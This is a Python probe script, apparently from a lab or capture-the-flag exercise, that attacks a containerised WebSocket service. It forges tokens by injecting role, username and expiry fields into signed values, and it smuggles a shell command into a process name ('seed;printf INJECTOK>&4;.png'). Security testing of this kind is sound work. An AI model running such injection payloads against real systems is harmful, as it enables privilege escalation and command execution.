#!/usr/bin/env python3
import json
from pathlib import Path

import whws_auth_frame_confusion as base


ATT = Path(__file__).resolve().parent
OUT = ATT / "whws_token_payload_injection_probe"


def decode_left(token):
    import base64
    left = token.split(".", 1)[0]
    pad = "=" * ((4 - len(left) % 4) % 4)
    return base64.urlsafe_b64decode((left + pad).encode()).decode("utf-8", "replace")


def main():
    base.reset_runtime()
    proc = None
    result = {"tests": []}
    try:
        proc = base.start_container()
        process = '{"type":"process","name":"seed;printf INJECTOK>&4;.png"}'
        specs = [
            ("baseline_reader_member", "reader", "member"),
            ("baseline_whale_admin", "whale", "admin"),
            ("username_inject_role_admin", "reader|role=admin", "member"),
            ("username_inject_whale_role_admin", "reader|username=whale|role=admin", "member"),
            ("role_inject_username_whale_admin", "reader", "member|username=whale|role=admin"),
            ("whale_role_admin_extra_field", "whale", "admin|x=y"),
            ("whale_role_admin_duplicate_member", "whale", "admin|role=member"),
            ("whale_username_exp_inject", "whale|exp=9999999999", "admin"),
            ("exp_in_role_inject", "whale", "admin|exp=9999999999"),
        ]
        for label, username, role in specs:
            rec = {"label": label, "username_arg": username, "role_arg": role}
            try:
                tok = base.signer_token(username, role)
                rec["payload"] = decode_left(tok)
                frames = ['{"type":"auth","token":%s}' % json.dumps(tok), process]
                ws = base.ws_try(label, frames)
                rec.update({"returncode": ws["returncode"], "recv": ws["recv"], "stderr": ws["stderr"]})
            except Exception as e:
                rec["error"] = type(e).__name__
                rec["message"] = str(e)
            result["tests"].append(rec)
        result["auth_ok"] = [t["label"] for t in result["tests"] if any('"auth","ok":true' in x for x in t.get("recv", []))]
        result["process_ok"] = [t["label"] for t in result["tests"] if any('"process","ok":true' in x or "INJECTOK" in x for x in t.get("recv", []))]
        result["not_allowed"] = [t["label"] for t in result["tests"] if any("not allowed" in x for x in t.get("recv", []))]
        result["auth_fail"] = [t["label"] for t in result["tests"] if any('"auth","ok":false' in x or '"error"' in x for x in t.get("recv", []))]
    finally:
        base.run(["docker", "rm", "-f", base.NAME])
        if proc and proc.poll() is None:
            proc.kill()
    OUT.mkdir(exist_ok=True)
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    summary = {
        "test_count": len(result["tests"]),
        "auth_ok": result.get("auth_ok", []),
        "process_ok": result.get("process_ok", []),
        "not_allowed": result.get("not_allowed", []),
        "auth_fail": result.get("auth_fail", []),
        "payloads": {t["label"]: t.get("payload") for t in result["tests"]},
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
